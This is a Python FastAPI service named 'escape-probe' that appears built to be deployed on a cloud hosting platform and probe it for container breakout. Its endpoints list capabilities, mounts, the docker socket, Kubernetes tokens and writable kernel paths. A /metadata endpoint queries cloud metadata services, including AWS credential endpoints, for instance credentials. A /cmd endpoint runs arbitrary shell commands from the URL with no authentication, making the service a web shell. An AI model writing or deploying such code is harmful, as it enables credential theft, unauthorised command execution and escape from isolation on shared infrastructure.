import os, subprocess, json
from fastapi import FastAPI
app = FastAPI()

def run(cmd, timeout=5):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return {"stdout": r.stdout[:4000], "stderr": r.stderr[:2000], "rc": r.returncode}
    except Exception as e:
        return {"error": str(e)}

def read(path):
    try:
        with open(path) as f:
            return f.read(4000)
    except Exception as e:
        return str(e)

def exists(path):
    return os.path.exists(path)

@app.get("/")
def root():
    return {"status": "escape-probe", "endpoints": [
        "/kernel", "/caps", "/mounts", "/cgroups",
        "/devices", "/net", "/metadata", "/procs",
        "/escape-vectors", "/cmd?c=id"
    ]}

@app.get("/kernel")
def kernel():
    return {
        "uname": run("uname -a"),
        "kernel_version": read("/proc/version"),
        "os_release": run("cat /etc/os-release 2>/dev/null"),
    }

@app.get("/caps")
def caps():
    status = read("/proc/self/status")
    cap_lines = [l for l in status.split('\n') if l.startswith('Cap')]
    parsed = {}
    for l in cap_lines:
        if ':' in l:
            k, v = l.split(':', 1)
            parsed[k.strip()] = v.strip()
    return {
        "proc_caps": parsed,
        "capsh": run("capsh --print 2>/dev/null || true"),
        "id": run("id"),
        "seccomp": read("/proc/self/status").split("Seccomp:")[1].split("\n")[0].strip() if "Seccomp:" in (read("/proc/self/status") or "") else "not found",
    }

@app.get("/mounts")
def mounts():
    return {
        "mountinfo": read("/proc/self/mountinfo"),
        "df": run("df -h"),
        "docker_sock": exists("/var/run/docker.sock"),
        "containerd_sock": exists("/run/containerd/containerd.sock"),
        "k8s_sa": exists("/var/run/secrets/kubernetes.io/serviceaccount"),
        "sensitive": {
            "sysrq": exists("/proc/sysrq-trigger"),
            "kcore": exists("/proc/kcore"),
            "sys_kernel": exists("/sys/kernel"),
            "cgroup_root": exists("/sys/fs/cgroup"),
            "core_pattern": read("/proc/sys/kernel/core_pattern") if exists("/proc/sys/kernel/core_pattern") else "N/A",
        },
    }

@app.get("/cgroups")
def cgroups():
    return {
        "self_cgroup": read("/proc/1/cgroup"),
        "controllers": read("/sys/fs/cgroup/cgroup.controllers") if exists("/sys/fs/cgroup/cgroup.controllers") else "N/A",
        "memory_max": read("/sys/fs/cgroup/memory.max") if exists("/sys/fs/cgroup/memory.max") else "N/A",
        "cpu_max": read("/sys/fs/cgroup/cpu.max") if exists("/sys/fs/cgroup/cpu.max") else "N/A",
        "pids_max": read("/sys/fs/cgroup/pids.max") if exists("/sys/fs/cgroup/pids.max") else "N/A",
    }

@app.get("/devices")
def devices():
    return {
        "dev_ls": run("ls -la /dev/ 2>/dev/null"),
        "dev_mem": exists("/dev/mem"),
        "dev_kmem": exists("/dev/kmem"),
        "dev_sda": exists("/dev/sda"),
        "dev_fuse": exists("/dev/fuse"),
    }

@app.get("/net")
def net():
    return {
        "ip_addr": run("ip addr 2>/dev/null || cat /proc/net/if_inet6"),
        "ip_route": run("ip route 2>/dev/null || cat /proc/net/route"),
        "arp": run("cat /proc/net/arp"),
        "resolv": read("/etc/resolv.conf"),
        "listen": run("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"),
    }

@app.get("/metadata")
def metadata():
    targets = {
        "imdsv1": "curl -sf --max-time 3 http://169.254.169.254/latest/meta-data/ 2>&1",
        "imdsv2_token": "curl -sf --max-time 3 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds:60' 2>&1",
        "gcp": "curl -sf --max-time 3 -H 'Metadata-Flavor:Google' http://metadata.google.internal/computeMetadata/v1/ 2>&1",
        "koyeb_169": "curl -sf --max-time 3 http://169.254.169.254/ 2>&1",
        "ecs_creds": "curl -sf --max-time 3 http://169.254.170.2/v2/credentials 2>&1",
        "k8s_api": "curl -sfk --max-time 3 https://kubernetes.default.svc/ 2>&1",
    }
    return {k: run(v, timeout=5) for k, v in targets.items()}

@app.get("/procs")
def procs():
    return {
        "ps": run("ps auxww 2>/dev/null || ps -ef"),
        "pid1_cmdline": read("/proc/1/cmdline").replace('\x00', ' ') if exists("/proc/1/cmdline") else "N/A",
        "pid1_environ_readable": os.access("/proc/1/environ", os.R_OK),
        "proc_count": run("ls /proc/ | grep -c '^[0-9]'"),
    }

@app.get("/escape-vectors")
def escape_vectors():
    c = {}
    c["running_as_root"] = run("id -u")["stdout"].strip() == "0"
    c["privileged_env"] = os.environ.get("KOYEB_PRIVILEGED", "?")
    c["docker_sock"] = exists("/var/run/docker.sock")
    c["k8s_sa_token"] = exists("/var/run/secrets/kubernetes.io/serviceaccount/token")
    c["writable_sys"] = os.access("/sys", os.W_OK)
    c["writable_proc_sys"] = os.access("/proc/sys", os.W_OK)
    c["core_pattern_w"] = os.access("/proc/sys/kernel/core_pattern", os.W_OK) if exists("/proc/sys/kernel/core_pattern") else False
    c["sysrq_w"] = os.access("/proc/sysrq-trigger", os.W_OK) if exists("/proc/sysrq-trigger") else False
    c["release_agent_w"] = os.access("/sys/fs/cgroup/release_agent", os.W_OK) if exists("/sys/fs/cgroup/release_agent") else False
    c["apparmor"] = read("/proc/self/attr/current").strip() if exists("/proc/self/attr/current") else "N/A"
    c["can_mount"] = run("mount -t tmpfs none /tmp/_mt 2>&1; umount /tmp/_mt 2>/dev/null; rmdir /tmp/_mt 2>/dev/null")
    c["can_mknod"] = run("mknod /tmp/_nd b 8 0 2>&1; rm -f /tmp/_nd")
    c["nsenter"] = run("which nsenter 2>/dev/null")
    c["ptrace_scope"] = read("/proc/sys/kernel/yama/ptrace_scope").strip() if exists("/proc/sys/kernel/yama/ptrace_scope") else "N/A"
    c["net_raw"] = run("ping -c1 -W1 127.0.0.1 2>&1 | head -2")
    c["unshare"] = run("unshare --user id 2>&1 | head -2")
    return c

@app.get("/cmd")
def cmd(c: str = "id"):
    return run(c, timeout=10)

@app.get("/health")
def health():
    return {"ok": True}
